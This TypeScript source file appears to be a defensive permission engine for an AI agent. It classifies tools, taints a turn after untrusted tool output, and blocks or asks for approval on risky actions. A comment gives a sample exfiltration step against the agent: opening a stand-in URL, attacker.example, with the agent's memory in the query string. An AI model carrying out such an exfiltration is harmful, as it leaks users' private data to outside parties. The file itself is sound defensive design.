/**
 * Permission Engine (PLAN 9.1-9.3). The model proposes; this decides. Pure: no I/O, no model.
 */

export const ACTION_CLASSES = [
  'Read',
  'Launch',
  'Control',
  'Write',
  'Destructive',
  'Delegate',
  'External',
  'Financial',
] as const;
export type ActionClass = (typeof ACTION_CLASSES)[number];

export interface ToolPolicy {
  readonly actionClass: ActionClass;
  /** Every output field is typed and produced by first-party code (9.3): its result does not taint. */
  readonly structuredOnly: boolean;
  /** Argument names that carry free text to a third party (9.8). */
  readonly freeTextArgs?: readonly string[];
  /**
   * The server names the exact target before acting, and the approval is bound to it (9.4). Such a
   * call is asked every time: pre-approving a pack does not pre-approve a target.
   */
  readonly boundTarget?: boolean;
}

/** Every tool must be registered here, with its class, in the PR that adds it (PLAN 19, rule 4). */
export const TOOL_POLICIES: Readonly<Record<string, ToolPolicy>> = {
  'filesystem.list': { actionClass: 'Read', structuredOnly: false },
  'filesystem.read': { actionClass: 'Read', structuredOnly: false },
  'system.status': { actionClass: 'Read', structuredOnly: true },
};

/** Per-turn state. Taint only ever goes from clean to tainted within a turn. */
export interface TurnState {
  tainted: boolean;
  /** Tools the user pre-approved for this profile (e.g. a capability pack). */
  readonly preApproved: ReadonlySet<string>;
  /** The turn's profile (ADR 0019): its packs decide which tools exist for this turn. */
  readonly profileId?: string;
}

export type Decision =
  | { readonly kind: 'allow' }
  | { readonly kind: 'ask'; readonly reason: string }
  | { readonly kind: 'block'; readonly reason: string };

const allow: Decision = { kind: 'allow' };
const ask = (reason: string): Decision => ({ kind: 'ask', reason });
const block = (reason: string): Decision => ({ kind: 'block', reason });

const FREE_TEXT_LIMIT = 120;

export function decide(
  tool: string,
  args: Readonly<Record<string, unknown>>,
  turn: Readonly<TurnState>,
  policies: Readonly<Record<string, ToolPolicy>> = TOOL_POLICIES,
): Decision {
  const policy = policies[tool];
  if (policy === undefined) return block('unregistered tool');
  const pre = turn.preApproved.has(tool);
  const freeText = (policy.freeTextArgs ?? []).filter((k) => typeof args[k] === 'string');

  switch (policy.actionClass) {
    case 'Read':
      return allow;
    case 'Launch':
    case 'Control': {
      // 9.8: free text leaving the machine is External in a tainted turn. A URL is free text too:
      // opening attacker.example/?d=<memory> is exfiltration (threat AB13), pre-approved or not.
      if (freeText.length > 0) {
        if (turn.tainted) return block('free text to a third party in a tainted turn');
        const long = freeText.some((k) => String(args[k]).length > FREE_TEXT_LIMIT);
        if (long) return ask('free text longer than 120 characters');
      }
      const cls = policy.actionClass === 'Launch' ? 'launch' : 'control';
      return pre ? allow : ask(`${cls} needs approval`);
    }
    case 'Write':
      if (turn.tainted) return ask('write in a tainted turn');
      return pre && policy.boundTarget !== true ? allow : ask('write needs approval');
    case 'External':
    case 'Destructive':
    case 'Financial':
      // 9.3: the exfiltration leg is removed while the turn is tainted.
      if (turn.tainted) return block(`${policy.actionClass} action in a tainted turn`);
      return ask(`${policy.actionClass} action needs approval every time`);
    case 'Delegate':
      return ask(turn.tainted ? 'delegate in isolated mode' : 'delegate needs approval');
  }
}

/** After a tool result enters the context: anything not structured-only taints the turn. */
export function taintAfter(
  tool: string,
  turn: TurnState,
  policies: Readonly<Record<string, ToolPolicy>> = TOOL_POLICIES,
): void {
  if (policies[tool]?.structuredOnly !== true) turn.tainted = true;
}

/** 9.3: memory proposed in a tainted turn is stored only as an unconfirmed candidate. */
export const memoryWriteMode = (turn: Readonly<TurnState>): 'confirmed' | 'candidate' =>
  turn.tainted ? 'candidate' : 'confirmed';
